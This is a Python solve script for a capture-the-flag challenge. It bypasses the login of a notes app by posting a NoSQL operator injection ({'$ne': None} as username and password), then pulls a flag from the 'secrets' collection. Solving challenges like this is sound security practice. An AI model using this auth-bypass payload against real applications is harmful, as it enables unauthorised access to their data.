#!/usr/bin/env python3
"""Bypass SecureNotes authentication and enumerate its document collections."""

from __future__ import annotations

import argparse
import os
import re

import requests


BASE = "https://pointeroverflowctf.com/challenges/no-structure-required/notes-app"


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument(
        "--session",
        default=os.environ.get("POCTF_SESSION"),
        help="platform session cookie value (or set POCTF_SESSION)",
    )
    args = parser.parse_args()
    if not args.session:
        parser.error("supply --session or POCTF_SESSION")

    with requests.Session() as session:
        # This is deliberately a document rather than two strings. The
        # application passes each value straight to the document-store query.
        session.cookies.set("session", args.session, domain="pointeroverflowctf.com", path="/")
        login = session.post(
            f"{BASE}/login",
            json={"username": {"$ne": None}, "password": {"$ne": None}},
            timeout=15,
        )
        login.raise_for_status()
        if not login.json().get("ok"):
            raise RuntimeError(f"login bypass failed: {login.text}")

        secrets = session.get(f"{BASE}/browse", params={"col": "secrets"}, timeout=15)
        secrets.raise_for_status()
        match = re.search(r"POCTF\{[^}]+\}", secrets.text)
        if not match:
            raise RuntimeError("the secrets collection did not expose a flag")
        print(f"[+] FLAG: {match.group(0)}")


if __name__ == "__main__":
    main()
